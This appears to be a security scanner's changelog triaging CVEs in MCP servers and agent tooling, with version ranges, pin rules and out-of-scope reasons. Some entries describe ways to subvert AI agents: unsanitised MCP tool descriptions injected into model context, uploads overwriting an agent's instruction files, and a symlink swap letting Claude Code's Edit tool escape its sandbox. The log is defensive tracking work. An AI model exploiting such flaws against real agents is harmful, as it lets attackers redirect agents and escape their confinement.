`<= 1.4.3`. Checked in the published packages: 0.47.0, the first release (2026-02-23), and
1.4.3 pass the string to `execFileSync("pnpm", ["add", spec])` as given; 1.4.4 refuses
`file:`, `npm:`, `git+` and URL aliases and adds `--ignore-scripts`. The `functype`
library, published from the same repository, is not affected and is the second negative
fixture. `latest` is 1.26.0, so a stated version is required, and the README's own `npx
functype-mcp-server` is not reported.

### CVE-2026-117567 (#1107): deferred 2026-11-11 (target 2026-11-25), no release

esp-mcp is a VulnCheck record against a commit, like Kali-GPT, hagent and nmap-mcp on
2026-10-28. NVD: "esp-mcp through commit 28afddf contains an OS command injection
vulnerability that allows attackers to run arbitrary commands by supplying shell
metacharacters in MCP tool parameters." Checked in the repository: horw/esp-mcp has no tags
or releases, its pyproject.toml names `esp-mcp` 0.1.0, and neither PyPI nor npm has that
name (PyPI's `esp-idf-mcp` is another project). The README runs a clone with `uv
--directory <path> run main.py`, which names nothing a pin reads. At 28afddf, the newest
commit (2025-12-27), `main.py` builds `idf.py` command strings from the `target`, `port`,
`project_path` and `project_name` parameters for `asyncio.create_subprocess_shell`, and
horw/esp-mcp#49 is open. Deferred to 2026-11-25 to re-check for a release, like #1109,
#1110 and #1114: a release on PyPI, or a tag that holds the flawed code, makes it a pin on
that name. #1107 stays open with `cve-deferred`.

### CVE-2026-117560, CVE-2026-61546 and CVE-2026-61542 (#1105, #1131, #1132): out of scope 2026-11-11

**The ATXP Gemini CLI extension is out of scope, non-pinnable.** NVD: "ATXP Gemini CLI
extension through 1.0.0 contains an OS command injection vulnerability in runAtxp() that
allows attackers to execute shell commands through unsanitized MCP tool parameters." The
extension (atxp-dev/atxp) is installed into Gemini CLI from its GitHub repository. Its
package.json name, `@atxp/gemini-cli-extension`, was never published to npm; npm's `atxp`
is atxp-dev/cli, the CLI the extension's server runs as `npx atxp@latest`; and VulnCheck's
CNA data names no package. The v1.0.0 tag (4e88b02) holds the `execSync` template the record
cites, nothing since has changed it, and atxp-dev/atxp#15 is open. AAK reads no Gemini CLI
extension, and no file a project keeps states which version a user installed.

**AnkiMCP is out of scope, non-pinnable.** NVD: "AnkiMCP is an Anki addon that implements an
MCP server, enabling AI assistants to interact with the Anki flashcard application. Prior to
version 0.21.0, `anki_mcp_server/mcp_server.py` globally disables FastMCP DNS-rebinding
protection". The add-on (ankimcp/anki-mcp-server-addon) is installed into the Anki desktop
app from AnkiWeb, from the `.ankiaddon` file on its GitHub releases or from nixpkgs, and
GHSA-j9xx-59ph-wmr6 lists its ecosystem as "other". It is on neither PyPI nor npm: PyPI's
`anki-mcp-server` and `anki-mcp`, and npm's `anki-mcp-server`, are other projects. A client
config names only the listener's URL, `http://127.0.0.1:3141`, which states no add-on
version. Fixed in 0.21.0 (2026-06-18).

**Gearboy is out of scope, non-pinnable.** NVD: "Gearboy is a Game Boy, Game Boy Color, and
Super Game Boy emulator and debugger with an embedded MCP server. Gearsystem, the affected
component, has an optional `--mcp-http` mode that accepts unauthenticated MCP requests from
any reachable network peer despite localhost-only documentation and logging." The record
mixes two of drhelius's emulators: the CNA title reads "Gearboy advisory / Gearsystem body",
GHSA-fmvx-487g-mrww on the Gearboy repository describes Gearsystem and names
`io.github.drhelius/gearsystem`, and the CNA's affected product is Gearboy below 3.8.7,
whose fix commit (e2ead98) changes the same `mcp_transport.h` in the Gearboy repository.
Either way it is a desktop emulator shipped as GitHub release builds (desktop archives, a
libretro core and `.mcpb` bundles for Claude Desktop), on no registry, and no file AAK reads
states its version.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-117558 | 7.8 | `@ai-sdlc/plugin-mcp-server` (npm) | **New pin** `AAK-MCP-AISDLC-CVE-2026-117558-001` (HIGH): 0.8.1 up to 0.32.0, a stated version required. | #1103 |
| CVE-2026-117559 | 7.8 | `droidmind` (PyPI) | **New pin** `AAK-MCP-DROIDMIND-CVE-2026-117559-001` (HIGH): every version, 0.2.0 to 0.4.0. No fixed release. | #1104 |
| CVE-2026-117561 | 7.8 | `sf-mcp` (npm) | **New pin** `AAK-MCP-SFMCP-CVE-2026-117561-001` (HIGH): every version, 1.1.0 to 1.3.2. No fixed release. | #1106 |
| CVE-2026-118668 | 8.6 (4.0) | `langgraph-api` (PyPI) | **New pin** `AAK-MCP-LANGGRAPH-API-CVE-2026-118668-001` (HIGH): 0.1.2 up to 0.15.0, the 0.12, 0.13 and 0.14 lines included, a stated version required. | #1133 |
| CVE-2026-59176 | 7.8 | `functype-mcp-server` (npm) | **New pin** `AAK-MCP-FUNCTYPE-CVE-2026-59176-001` (HIGH): 0.47.0 up to 1.4.4, a stated version required. | #1139 |
| CVE-2026-117560 | 7.8 | ATXP Gemini CLI extension (`github.com/atxp-dev/atxp`) | **Out of scope**, non-pinnable: installed from its repository, on no registry. Affected through 1.0.0; no fixed release. | #1105 |
| CVE-2026-61546 | 8.8 (4.0) | AnkiMCP (Anki add-on, `github.com/ankimcp/anki-mcp-server-addon`) | **Out of scope**, non-pinnable: installed into the Anki desktop app, on no registry. Fixed in 0.21.0. | #1131 |
| CVE-2026-61542 | 8.6 | Gearboy (desktop emulator, `github.com/drhelius/Gearboy`) | **Out of scope**, non-pinnable: release builds only, on no registry. Fixed in 3.8.7. | #1132 |

CVE-2026-117567 has no row: a row is a coverage claim, and it has none. CVSS is each record's
CVSS 3.1 score where it has one: VulnCheck's for its four records (their CVSS 4.0 score is
8.5) and GitHub's for Gearboy and functype-mcp-server. GitHub scored CVE-2026-118668 and
CVE-2026-61546 in CVSS 4.0 only.

## 2026-11-11 (v0.6.35): ten keyword-feed matches, two new pins, one floor raised, one advisory-feed record, six out of scope

The watcher filed these ten from NVD's keyword feed between 29 Oct and 3 Nov, and each
was deferred with no scope claimed so 0.6.30 to 0.6.33 could ship. Each is read here
against NVD's API record, its CVE record, OSV and the published artifacts, all on
2026-11-11, and NVD text is quoted from the API record. Every coverage claim below was
measured with the scanner on a firing fixture and a negative one
(tests/test_cve_batch_2026_11_11_kw_b.py).

### CVE-2026-62264 (#1187): new pin 2026-11-11

**PDF Reader MCP gets `AAK-MCP-PDFREADER-CVE-2026-62264-001`: npm
`@sylphx/pdf-reader-mcp` from 2.2.0 below 3.0.1, HIGH.** NVD: "when `MCP_TRANSPORT=http`
enables the opt-in HTTP server, `@sylphx/pdf-reader-mcp` reads `MCP_API_KEY` and logs
that `X-API-Key` authentication is enabled but never validates the `X-API-Key` header on
incoming requests." GHSA-q344-5v34-gm84 and OSV give the same range. Checked in the
published dist/index.js: 2.1.0 has no HTTP transport; 2.2.0 and 3.0.0 read the key and
pass it to nothing but a log line, with the listener on 0.0.0.0 by default; 3.0.1 hands
it to the transport, which answers a missing or wrong header with 401, and binds
127.0.0.1 by default. The repository is now SylphxAI/anymd, and npm's `latest` for this
name is 8.5.11, an alias that runs anymd, so an unversioned launch installs a fixed
release and the pin needs a stated version. `@sylphx/anymd` first shipped at 7.0.0,
after the fix. PyPI's `pdf-reader-mcp` is zixma13's, another project, and a negative
test. The pin reads the version, not `MCP_TRANSPORT`, so a server on stdio, the
default, is reported too, and the limitations say so.

### CVE-2026-118667 (#1146): new pin 2026-11-11

**LangGraph SDK gets `AAK-MCP-LANGGRAPHSDK-CVE-2026-118667-001`: `langgraph-sdk` from
0.4.0 below 0.4.6, MEDIUM.** NVD: "the synchronous and asynchronous v3 stream get_tree
and _fetch_state helpers interpolate caller-controlled assistant_id and thread_id values
into authenticated GET request paths without using _quote_path_param." Checked in the
wheels: 0.3.15 has no stream module, 0.4.0 and 0.4.5 build `/assistants/{id}/graph` and
`/threads/{id}/state` from the raw ids, and 0.4.6 encodes both (langgraph#9213,
d89c7e10). It is its own rule beside `AAK-MCP-LANGGRAPHSDK-CVE-2026-104873-001`, which is
HIGH and an auth-decorator flaw, so 0.4.0 to 0.4.3 get both findings. Non-MCP LangGraph
records with an artifact have been pinned, as the CLI and checkpointer rows of
2026-10-24 were. The advisory and NVD also list `langgraph` 1.2.3 to 1.2.13 "when
RemoteGraph v3 streaming uses an affected langgraph-sdk version". Those releases carry
none of the code: they accept `langgraph-sdk` from 0.4.2, and 1.2.14 raises that to
0.4.6. So only the SDK is pinned. A lockfile or requirements file that states an
affected SDK beside langgraph is reported, and a bare `langgraph==1.2.13`, which
resolves today's 0.4.14, is not. `latest` is 0.4.14, so a stated version is required.

### CVE-2026-88968 (#1185): floor raised 2026-11-11

**Claude Code raises `AAK-CLAUDECODE-CVE-2026-40068-PIN-001` from 2.1.179 to 2.1.251.**
NVD: "Prior to 2.1.251, the Edit tool validates a target using pathname and symlink
resolution that is not bound to the underlying directory inode or file descriptor." On
macOS, code running in the Bash sandbox swaps an in-workspace parent directory for a
symlink after the check, and the unsandboxed Edit writes a file outside the workspace.
GHSA-5xjx-9qx6-jcrv names `@anthropic-ai/claude-code` below 2.1.251 with no lower bound,
OSV holds it for 2.1.250 and not for 2.1.251, and the 2.1.251 CHANGELOG has the fix
("following a symlink swapped inside the working directory after the permission
check"). It is CVE-2026-103435's class, write-time symlink following, and HIGH like the
rule (CVSS 4.0 7.7), so the floor rises and the CVE joins the rule, as 103435 and 86063
did. The evidence still names each bug only in its range: CVE-2026-86063 now stops at
its 2.1.179 fix, and CVE-2026-88968 is named on every release below 2.1.251, as the
vendor gives it, so from 2.1.179 to 2.1.250 it is the only bug named. The limitations
add that the pin reads neither the platform nor the sandbox setting. The three older
safe fixtures moved from 2.1.179 to 2.1.251. npm's `stable` (2.1.311) and `latest`
(2.1.322) are both above the floor, and the LOW pin,
`AAK-MCP-CLAUDECODE-CVE-2026-103012-001`, is unchanged.

### CVE-2026-62331 (#1171): advisory feed 2026-11-11

**praktor gets no pin: `AAK-KNOWN-VULN-001` reports it from a go.mod after `aak update`,
HIGH.** NVD: "Prior to 0.9.1, both Telegram upload sites in `internal/telegram/bot.go`
concatenate the attacker-controlled document filename into a destination path without
sanitization". The file lands in the persistent agent workspace, where it can replace
the instruction files the Claude agent reads on later runs. Checked in the source at the
tags: every release from v0.0.1 to v0.9.0 builds the upload path from the raw name, and
v0.9.1 takes `path.Base` of it (praktor#228). praktor is a Go application that runs from
its image, `ghcr.io/mtzanidakis/praktor`, which its compose file pulls at `latest`. The
build workflow's cleanup step keeps the five newest package versions, and the registry
lists only `latest` and `v0.10.1` today, both fixed, so no tag a project could pull
holds the flaw and there is no image pin, as for Agent Mesh (#1047, #1048). The Go
module is where a project can still state an affected release, through a `require` and a
`tool` line. OSV holds GHSA-48v2-6jcm-fc99 and GO-2026-6908 for
`github.com/mtzanidakis/praktor`, introduced 0 and fixed 0.9.1, and the feed has read Go
since 0.6.34. Measured with the scanner on a feed holding both records as OSV returns
them (saved unedited under tests/fixtures/cves/cve-2026-62331-praktor/osv): a go.mod
requiring v0.9.0 fires once at HIGH and names 0.9.1, and v0.9.1 does not. The records
are not bundled, so without `aak update` nothing is reported.

### Six out of scope 2026-11-11

**Royal MCP (CVE-2026-111960, CVE-2026-111961; #1145, #1147).** NVD: "The Royal MCP
WordPress plugin before 1.5.10 does not perform object-level or post-type authorisation
checks in one of its search tools" (111960), and it "does not perform an object-level
permission check before duplicating a requested page" (111961). WPScan's CVE records
give 1.4.38 below 1.5.10, and every release below 1.5.10. It is the wordpress.org plugin
`royal-mcp` (1.5.16 on 2026-11-11), installed into a WordPress site. npm and PyPI have no
`royal-mcp`, and no file AAK reads states its version, the basis of the WordPress-plugin
rows of 2026-10-16 and 2026-10-17.

**AI Engine (CVE-2026-110732, #1186), as #1115 was.** NVD: the plugin "is vulnerable to
Missing Authorization in all versions up to, and including, 3.8.6", because the MCP
module's OAuth dynamic client registration endpoint is registered with `__return_true`
as its permission callback. It is the wordpress.org plugin `ai-engine` again, on neither
npm nor PyPI. The changeset Wordfence cites runs from 3.8.6 to 3.8.7, and 3.9.3 is
current.

**Claude Desktop (CVE-2026-88066, #1188).** NVD: "Prior to 1.8089.0, Claude Desktop on
Windows invokes git.exe through uv_spawn without an absolute path". GHSA-4p2j-qj3c-6x84
names the package "Claude Desktop" in the ecosystem "anthropic": the desktop app, which
ships from Anthropic and on no registry, like LM Studio (#1154). The CVE record's CNA
data names vendor `anthropics` and product `claude-code`, the repository the advisory
sits in, the same pair CVE-2026-88968 uses for the npm CLI. So `data/cna_package_map.json`
must not map that pair to `@anthropic-ai/claude-code`: the desktop range, below
1.8089.0, would report every 1.x CLI release. A test holds that NVD's record (saved
unedited under tests/fixtures/nvd_cna) maps to no package.

**Zuke (CVE-2026-119287, #1174).** NVD: "Prior to 1.51.0, the @zuke/core MCP registry
mode accepts command-form registry descriptors without applying the
ZUKE_REGISTRY_LAUNCH_HOSTS authorization enforced for remote module descriptors."
`@zuke/core` is published on JSR only (1.81.0 on 2026-11-11), and GHSA-2rmh-5cw4-33gr
names no ecosystem. npm has no `@zuke/core`, and PyPI's `zuke` is the Python SDK
(zuke-build/zuke-python), which the advisory does not name. A project names the core in
deno.json or a `jsr:` import, and AAK reads neither; the MCP config `zuke setup --mcp`
writes runs `deno run -A zuke.ts mcp` or the compiled `zuke mcp`, and neither states a
version. A test holds that a deno.json naming 1.50.0 is not read. A JSR reader would
make it pinnable.

**The Linux kernel (CVE-2026-99164, #1181), an unrelated match.** It fixes slab
corruption from undersized DMA bounce buffers in the i.MX SPI driver. The record's only
text containing "mcp" is `mcp251xfd`, a Microchip CAN controller driver, and
`__pi_memcpy_generic`, and its description passed the watcher's relevance check only on
"an LLM was used to identify the size mismatch". No MCP or agent software is involved.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-62264 | 7.5 | `@sylphx/pdf-reader-mcp` (npm) | **New pin** `AAK-MCP-PDFREADER-CVE-2026-62264-001` (HIGH): 2.2.0 up to 3.0.1, a stated version required. | #1187 |
| CVE-2026-118667 | 4.3 | `langgraph-sdk` (PyPI) | **New pin** `AAK-MCP-LANGGRAPHSDK-CVE-2026-118667-001` (MEDIUM): 0.4.0 up to 0.4.6, a stated version required. | #1146 |
| CVE-2026-88968 | 7.7 (4.0) | `@anthropic-ai/claude-code` (npm) | **Floor raised** on `AAK-CLAUDECODE-CVE-2026-40068-PIN-001`: 2.1.179 to 2.1.251, and the CVE joins the rule. | #1185 |
| CVE-2026-62331 | 8.2 | `github.com/mtzanidakis/praktor` (Go) | **Advisory feed, after `aak update`**: `AAK-KNOWN-VULN-001` reports a go.mod requiring it below v0.9.1, HIGH. No pin. | #1171 |
| CVE-2026-111960 | 4.3 | Royal MCP (wordpress.org plugin `royal-mcp`) | **Out of scope**, non-pinnable: no artifact AAK reads. Affected 1.4.38 up to 1.5.10. | #1145 |
| CVE-2026-111961 | 3.8 | Royal MCP (wordpress.org plugin `royal-mcp`) | **Out of scope**, non-pinnable, on the same basis. Affected below 1.5.10. | #1147 |
| CVE-2026-110732 | 7.5 | AI Engine (wordpress.org plugin `ai-engine`) | **Out of scope**, non-pinnable: no artifact AAK reads. Affected up to and including 3.8.6; fixed in 3.8.7. | #1186 |
| CVE-2026-88066 | 7.5 (4.0) | Claude Desktop (desktop app) | **Out of scope**: the app is on no registry, and its record maps to no package. Fixed in 1.8089.0. | #1188 |
| CVE-2026-119287 | 8.0 | `@zuke/core` (JSR) | **Out of scope**: published on JSR only, which AAK does not read. Fixed in 1.51.0. | #1174 |
| CVE-2026-99164 | 7.8 | Linux kernel (`spi-imx`) | **Out of scope**: an unrelated match on `mcp251xfd` and "LLM". | #1181 |

CVSS is NVD's CVSS 3.1 score, or its CVSS 4.0 score where NVD has only that, marked
(4.0): GitHub's for the six GitHub records, Wordfence's for AI Engine, the kernel CNA's
for CVE-2026-99164, and CISA-ADP's for the two Royal MCP records, whose CNA gave none.

## 2026-11-11 (v0.6.35): #1066, #1067 and #1215 to #1219, three new pins, one in the advisory feed, three out of scope

The watcher opened five `cve-response` issues at 19:44Z on 2026-11-10 (#1215 to #1219).
#1066 and #1067 date from 2026-10-21, deferred then as pins scoped but not written. Three
get new pins, each measured with the scanner on a firing fixture and a negative one after
its range was read in the published artifacts. One is reported by `AAK-KNOWN-VULN-001`
after `aak update`, as it has been since 0.6.34, and three are out of scope. Each title and
`sev/` label matches the record's score, so nothing was corrected first. NVD text is quoted
from the API records, read on 2026-11-11.

### CVE-2026-113731 (#1066): new pin 2026-11-11

**djust gets `AAK-MCP-DJUST-CVE-2026-113731-001`: PyPI `djust` from 0.9.0 below 1.0.10,
from 1.1.0 below 1.1.7 and from 1.2.0 below 1.2.4, LOW.** NVD: "From 0.9.0 until 1.0.10,
1.1.7, 1.2.4, and 1.3.0rc8, the find_handlers_for_template MCP tool in
python/djust/mcp/server.py accepts an existing absolute template_path and reads it without
restricting the resolved path to the project or configured template directories."
Checked in the PyPI sdists: 0.4.4 has no such tool, and 0.9.0, the next release, reads an
absolute path as given; 1.0.9, 1.1.6, 1.2.3, 1.3.0rc4 and 1.3.0rc7 still do, and 1.0.10,
1.1.7, 1.2.4, 1.3.0rc8 and 1.3.0 resolve the path and keep it inside the template roots
(`_path_within`). The 1.1 and 1.2 lines sort above the 1.0.10 floor, so they are `also`
ranges on one row. 1.3.0rc4 to 1.3.0rc7 are affected but read as 1.3.0, which is fixed,
since a pre-release folds into its release, so the pin cannot report them; the rule says
so and a test pins it, the same limit as LiteLLM's 1.104.0rc1 (#1081). `latest` is 1.3.2,
fixed, so a stated version is required. OSV's GHSA-r57g-mc79-8hj2 carries all four ranges
for PyPI `djust`, so after `aak update` `AAK-KNOWN-VULN-001` reports the same releases and
1.3.0rc4 to rc7 too, at MEDIUM, since the feed puts any score below 7.0 at MEDIUM: a
lockfile on 1.0.9 then gets both findings. NVD's CNA record names no package.

### CVE-2026-114090 (#1067): new pin 2026-11-11

**The Trigger.dev CLI gets `AAK-MCP-TRIGGERDEV-CVE-2026-114090-001`: npm `trigger.dev`
from 4.0.0 below 4.5.4, HIGH.** NVD: "Trigger.dev cli-v3 from 3.0.0 before 4.5.4 contains
a missing authentication vulnerability in the trigger dev --mcp server, which binds all
network interfaces and exposes the /sse and /messages endpoints." The package npm carries
from packages/cli-v3 is `trigger.dev`. GHSA-pqmg-rq46-vm4m and the CNA's packageURL name
`@trigger.dev/cli-v3`, which npm does not have, so `aak update` files the record under a
name no project declares, and OSV holds it only as a git range. Checked in the npm
tarballs: 3.0.0 and 3.3.17, the newest 3.x release, have no `--mcp` option, so the range
starts at 4.0.0 and not at the advisory's 3.0.0; 4.0.0-v4-beta.0, 4.0.0 and 4.5.3 ship
`dist/esm/dev/mcpServer.js`, which serves `/sse` and `/messages` with no check and calls
`app.listen(options.port, ...)` with no host; 4.5.4 drops the option and the file. Its
stdio `trigger.dev mcp` command stays. Snapshot builds published as `0.0.0-<name>-<date>`
read as 0.0.0 and are not reported, though some carry the server
(0.0.0-re2-20250815162450 does). `latest` is 4.8.4, fixed, so a stated version is
required.

### CVE-2026-54140 (#1219): new image pin 2026-11-11

**OpenHuman's core image gets `AAK-MCP-OPENHUMAN-CVE-2026-54140-001`:
`ghcr.io/tinyhumansai/openhuman-core` from v0.54.0 below v0.57.12, HIGH.** NVD: "Before
0.57.13, OpenHuman places names, descriptions, titles, and parameter definitions returned
by configured external MCP servers into the agent model context without neutralizing
instructions or bounding the descriptive fields." OpenHuman (tinyhumansai/openhuman) ships
as desktop installers and as that GHCR image, tagged by release. Its Rust crate is named
`openhuman` but is not on crates.io, whose `openhuman` is a 2023 crate of OpenHuman-ai's,
and npm's and PyPI's `openhuman` are 2023 packages of other projects. NVD's CNA data names
no package, GHSA-g6j9-89xv-v752 gives the ecosystem as "other", and OSV holds the CVE only
as a git range, so the advisory feed cannot reach it, and the image tag is the version a
deployment states. Checked in the source at the commit each image's label names:
`src/openhuman/mcp_client/` is absent at v0.53.43 and ships in v0.54.0, with
`McpRemoteTool` and a tool that hands the model each remote tool's description. The fix,
00b8a669 (tinyhumansai/openhuman#3215, `sanitize.rs`), is not in v0.57.11 (8476248e) and
is in v0.57.12 (c903227e), one release below the advisory's 0.57.13: no git tag or GitHub
release names 0.57.12, but the image does, so the range ends there. `latest` was the
v0.64.15 digest on 2026-11-11, fixed. The desktop builds state no version AAK reads.

### CVE-2026-76892 (#1218): in the advisory feed since 0.6.34, after `aak update`

**`@tsparticles/mcp-server` gets no pin: `AAK-KNOWN-VULN-001` reports it after `aak
update`, as 0.6.34 already did.** NVD: "Prior to 4.3.1, the HTTP mode of
@tsparticles/mcp-server calls JSON.parse outside a request-local error boundary in the
POST /mcp handler in integrations/mcp-server/src/index.ts." 0.6.34 shipped a reviewed row
in data/cna_package_map.json that maps NVD's record, whose CNA data names no package, to
npm's `@tsparticles/mcp-server`, and OSV's npm export has carried GHSA-4p8p-pjpq-2w7h since
9 Nov, so `aak update` brings it in either way. Measured with the scanner on both records
as saved: a lockfile on 0.1.0 or 4.3.0 fires at HIGH and names 4.3.1, and 4.3.1 and 4.5.3
do not. There is no pin because no project can install an affected release: npm's
registry record lists 0.1.0, 4.1.3, 4.2.0, 4.2.1 and 4.3.0 among its publish times and
serves none of them (each version and tarball answers 404, on unpkg and jsDelivr too), so
4.3.1, which wraps the parse and answers 400, is the oldest release npm serves. The Docker
Hub image `tsparticles/mcp-server` starts on 10 Jul 2026, after 4.3.1, with the tags `v4`,
`v4.4.0` and `latest`. The source at the v4.2.0, v4.2.1 and v4.3.0 tags parses the body
with a bare `JSON.parse`. The record is not bundled, so a lockfile written before those
releases went is reported only after `aak update`. CVE-2026-76893 (one shared transport for
every client, fixed in 4.3.2) maps the same way and reports 4.3.1, which npm still serves;
no issue has named it.

### CVE-2026-121576, CVE-2026-112136 and CVE-2026-109492 (#1215, #1216, #1217): out of scope 2026-11-11

**MCP Server for WordPress (AtlasMCP) is out of scope, non-pinnable.** NVD: "Incorrect
Privilege Assignment vulnerability in AtlasAiDev MCP Server for WordPress
ai-workflow-automation-ai-agent-hub allows Privilege Escalation.This issue affects MCP
Server for WordPress: from n/a through 2.0.1." It is the wordpress.org plugin
`ai-workflow-automation-ai-agent-hub`, installed into a WordPress site, like DoubleScale
CRM (#1013) and xSpeed Cache (#1036). npm and PyPI have no package by that name or by
`mcp-server-for-wordpress`, and AAK reads no composer manifest, so a wpackagist
requirement is not read either. The plugin's 2.0.2 changelog (3 Nov 2026) says a
Subscriber could change their own role through an AI app and that this is fixed, crediting
Patchstack; wordpress.org lists 2.0.4 as the newest release.

**Mendix Studio Pro is out of scope, non-pinnable.** NVD: "The affected products MCP Server
does not properly restrict its HTTP listener to the loopback interface, leaving it
potentially exposed to remote systems." The MCP server is part of Studio Pro, Mendix's
desktop IDE, and Siemens' SSA-710379 names Studio Pro 11 from 11.15.0 below 11.16.0 and
Studio Pro 11.12 from 11.12.6 below 11.12.7, with port 7782 in its mitigation. No file AAK
reads states the IDE's version. npm's `mendix` follows Studio Pro's numbering (11.15.0,
11.16.0) but holds the pluggable-widgets API's type definitions, and its `index.js` only
throws if loaded at runtime, so a widget project that declares it states which API it
builds against, not which IDE runs; a pin on it would report widget projects for a flaw
their dependency does not have. The same advisory lists CVE-2026-112137 for the same
releases; no issue has named it.

**Microsoft MCP Gateway is out of scope, non-pinnable: no tag a project can name holds the
flaw.** NVD: "Authorization bypass through user-controlled key in Microsoft MCP Gateway
allows an authorized attacker to elevate privileges over a network." The gateway
(microsoft/mcp-gateway) ships from source and as the GHCR images `ghcr.io/microsoft/mcp-gateway`
and `ghcr.io/microsoft/tool-gateway`; NuGet's `ManagedCode.MCPGateway` is another project.
MSRC's affected-product record names `ghcr.io/microsoft/mcp-gateway:1.0.0` as the fixed
build, and the CNA's range (1.0.0.0 below 1.0.0) bounds nothing. Each image has two tags:
`1.0.0`, built on 14 Oct 2026 minutes after f57c4f04 ("Verify deployment ownership for
adapters and tools", the commit tagged v1.0.0), and `latest`, rebuilt from main on every
push and last built on 4 Nov 2026. Both name fixed builds, so a reference by tag cannot
name an affected one, and AAK keeps no list of the earlier builds' digests. A cluster still
running a `latest` pulled before 14 Oct runs an affected build that no file shows. MSRC's
FAQ says an authenticated caller could read another user's workload logs or disrupt that
user's workloads.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-113731 | 3.3 | `djust` (PyPI) | **New pin** `AAK-MCP-DJUST-CVE-2026-113731-001` (LOW): 0.9.0 up to 1.0.10, 1.1.0 up to 1.1.7 and 1.2.0 up to 1.2.4, a stated version required. 1.3.0rc4 to rc7 read as 1.3.0 and are not reported. | #1066 |
| CVE-2026-114090 | 7.1 | `trigger.dev` (npm) | **New pin** `AAK-MCP-TRIGGERDEV-CVE-2026-114090-001` (HIGH): 4.0.0 up to 4.5.4, a stated version required. | #1067 |
| CVE-2026-54140 | 8.3 | `ghcr.io/tinyhumansai/openhuman-core` (image) | **New image pin** `AAK-MCP-OPENHUMAN-CVE-2026-54140-001` (HIGH): v0.54.0 up to v0.57.12. | #1219 |
| CVE-2026-76892 | 8.7 (4.0) | `@tsparticles/mcp-server` (npm) | **Advisory feed, after `aak update`**, since 0.6.34: `AAK-KNOWN-VULN-001` reports below 4.3.1, HIGH. No pin: npm serves no affected release. | #1218 |
| CVE-2026-121576 | 8.8 | MCP Server for WordPress (wordpress.org plugin `ai-workflow-automation-ai-agent-hub`) | **Out of scope**, non-pinnable: no artifact AAK reads. Affected up to and including 2.0.1; fixed in 2.0.2. | #1215 |
| CVE-2026-112136 | 8.8 | Mendix Studio Pro (desktop IDE) | **Out of scope**, non-pinnable: no file AAK reads states the IDE's version, and npm's `mendix` is the widgets API's type definitions. Fixed in 11.16.0 and 11.12.7. | #1216 |
| CVE-2026-109492 | 8.8 | Microsoft MCP Gateway (`ghcr.io/microsoft/mcp-gateway`) | **Out of scope**, non-pinnable: both tags the images carry, `1.0.0` and `latest`, are fixed builds. | #1217 |

CVSS is each record's CVSS 3.1 score: GitHub's for djust and OpenHuman, VulnCheck's for
Trigger.dev, and Patchstack's, Siemens' and Microsoft's for the three out of scope.
CVE-2026-76892 has only GitHub's CVSS 4.0 score. Siemens also scores CVE-2026-112136 9.2
in CVSS 4.0, and VulnCheck CVE-2026-114090 7.6.

Dispositioned at 2026-11-11T05:34:00Z.

## 2026-11-11 (v0.6.35): twelve OSV records, three on existing rules, nine left to the advisory feed

The watcher's OSV source (#1122) filed these twelve on 28 and 29 Oct, for six packages the
pin tables name: `next` (#1125, #1126, #1134), `better-auth` (#1127, #1135, #1142, #1148),
`openclaw` (#1128), `litellm` (#1129, #1143), `@modelcontextprotocol/sdk` (#1141) and
`praisonai` (#1144). Each was deferred unread so a release could ship. Each is read here
against GitHub's advisory, OSV's record and an OSV query by package and version, NVD's API
record and the CNA record where there is a CVE, and the published packages, all on
2026-11-11; NVD and advisory text is quoted from those records. Three are flaws on the
surface an existing rule reports, inside its range, and join it. Nine are flaws in a web
framework, an auth library's sign-in flows or an LLM proxy's web routes, off the MCP surface
the pins on their package report, so they get no pin and `AAK-KNOWN-VULN-001` reports them
from OSV's records after `aak update`. None is bundled, so without `aak update` none of the
nine is reported. Measured twice: `aak update --nvd-days 0` into an empty HOME on 2026-11-11
wrote a feed of 39,428 entries (14.7 MB, under the size at which MEDIUM records are dropped)
holding all twelve, and lockfiles scanned against it fired on each record's affected releases
and not on its fixed ones; the tests rebuild that feed from the twelve records, saved unedited
under tests/fixtures/osv.

### GHSA-2464-fhr4-w9xw, GHSA-673q-mjm6-r5xr and CVE-2026-94482 (#1125, #1126, #1134): advisory feed 2026-11-11

**Next.js gets no pin; `AAK-KNOWN-VULN-001` reports all three after `aak update`.**
GHSA-2464-fhr4-w9xw: "A memory-related vulnerability has been discovered in an upstream
library used for Image Optimization can lead to possible remote code execution (RCE) when
Next.js runs on glibc-based Linux", `next` 10.0.0 up to 15.5.28 and 16.0.0 up to 16.4.1. The
library is `sharp`: 15.5.28 and 16.4.1 ask for `^0.35.5` where 15.5.27 and 16.4.0 took
`^0.35.4`, and OSV lists `sharp` below 0.35.5 itself (GHSA-wq5f-xc86-pv6w, CVE-2026-114111),
which `AAK-KNOWN-VULN-001` reports on the `sharp` entry of a lockfile that resolves `next`
16.4.1 beside `sharp` 0.35.4. GHSA-673q-mjm6-r5xr: "A vulnerability in applications using App
router with Cache Component can lead to remote code execution", 16.0.0 up to 16.4.1. NVD,
CVE-2026-94482: "From 13.0.0 until 15.5.28 and 16.4.1, crafted requests targeting App Router
applications with at least one Server Action can cause excessive CPU consumption and block
processing of further requests in the same process." The `next` pin,
`AAK-MCP-NEXTJS-CVE-2026-94486-001` (LOW), reports the `next dev` server's MCP endpoint, and
none of the three is on it. GitHub scores all three in CVSS 4.0 only, which the feed does not
score, so the findings take GitHub's labels: CRITICAL, CRITICAL and HIGH. Measured: `next`
12.3.4 fires GHSA-2464 alone, 13.0.0 and 15.5.27 fire it and CVE-2026-94482, 16.0.0 and 16.4.0
fire all three, and 9.5.5, 15.5.28 and 16.4.1 fire none. The ranges are the advisories'; they
were not read in the source.

### CVE-2026-110862, CVE-2026-109346, CVE-2026-110864 and CVE-2026-110861 (#1127, #1135, #1142, #1148): advisory feed 2026-11-11

**Better Auth gets no pin; `AAK-KNOWN-VULN-001` reports all four after `aak update`.** NVD:
"Better Auth from 1.4.0-beta.18 before 1.7.7 contains an authentication bypass vulnerability
that allows unauthenticated attackers to sign in as other users by reusing OAuth state values
as Magic Link tokens" (CVE-2026-110862); "better-auth from 1.3.8-beta.3 before 1.7.0-rc.3
contains a UI misrepresentation vulnerability in the deviceAuthorization plugin because GET
/device omits the requesting client_id and scope" (CVE-2026-109346); "Better Auth from
1.5.0-beta.12 before 1.7.7 contains an authentication bypass vulnerability in the OAuth Proxy
plugin that allows unauthenticated attackers to sign in as other users by forging encrypted
profiles" (CVE-2026-110864); and, in `better-auth` and `@better-auth/drizzle-adapter` from
